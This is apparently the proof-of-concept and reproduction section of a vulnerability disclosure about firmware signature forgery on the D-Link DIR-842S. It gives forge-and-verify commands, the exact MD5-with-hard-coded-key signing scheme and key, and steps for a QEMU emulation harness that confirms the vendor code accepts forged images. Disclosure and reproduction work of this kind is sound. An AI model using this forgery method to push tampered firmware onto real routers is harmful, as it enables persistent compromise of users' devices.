# PoC and reproduction

## 1. Forge a "signed" firmware image (static, no device needed)

    python3 poc/forge_firmware.py <official.bin> forged.bin --offset 0x380000 --patch 'PWNED-BY-CVE-POC!'
    python3 poc/forge_firmware.py forged.bin /dev/null --verify        # match=True
    python3 poc/forge_firmware.py <official.bin> tampered.bin --offset 0x380000 --patch 'PWNED-BY-CVE-POC!' --keep-digest
    python3 poc/forge_firmware.py tampered.bin /dev/null --verify      # match=False

The only "signature" of a DIR-842S (cr6b) image is
`MD5(hex2bin("bceef35b76dc4721bcce04d6d735b8b9") || image[0 : size-20])`, stored at
`image[size-20 : size-4]`; the last four bytes are the trailer `00 c0 ff ee`.
The key is a plaintext string in `usr/lib/libglobal.so` of the public firmware.

## 2. Emulation (full-system QEMU, mipsel)

| File | Purpose |
|---|---|
| `fwverify_shim.c` | freestanding MIPS32r2 `LD_PRELOAD` shim (no libc). Preloaded into the vendor CLI `/usr/bin/dmsc`; calls the vendor's `d_arch_init("libarch.so")` and `d_firmware_open()` on the image named in `/tmp/fwverify_target` and prints the return value. `d_mtd_get_size()` is interposed (16 MiB) because the emulated Malta board has no MTD flash. |
| `emu_guest.sh` | guest script: copies each image to `/tmp`, runs the shim, then a control run without the MTD stub |
| `vm_run.py` | host driver: boots the rootfs with the IotAgentQemu harness (`MicroVmSubstrate`, mipsel malta) and runs the guest script |
| `emu_output.txt` | verbatim capture of the run shown in `image/5_emulation.png` (the long QEMU argv and boot JSON lines are wrapped in the screenshot, kernel console lines omitted) |

Build the shim on the server:

    clang --target=mipsel-linux-gnu -march=mips32r2 -mabi=32 -msoft-float -fPIC -O2 \
        -fno-builtin -fno-stack-protector -nostdlib -shared -fuse-ld=lld -Wl,--build-id=none \
        -o fwverify_shim.so fwverify_shim.c
    # control build without the MTD-size stub:
    clang ... -DNO_MTD_STUB -o fwverify_shim_nostub.so fwverify_shim.c

Steps:

1. Unpack the rootfs: `dd if=fw.bin of=rootfs.bin bs=1 skip=$((0x280000)) count=6358610`,
   then `unsquashfs -d rootfs rootfs.bin` (conda env `iotverify`).
2. Put `official.bin`, `tampered.bin`, `forged.bin` and both shims into `rootfs/_emu/`.
3. Run the driver from a short directory (QEMU unix socket paths must be < 108 bytes):
   `cd <report_dir>/_work/vm && ~/.conda/envs/iotverify/bin/python ../vm_run.py ../emu_guest.sh ../emu_final.out`

The images are copied to `/tmp` inside the guest because the vendor code opens the
image `O_RDWR` and the emulated rootfs is read-only.
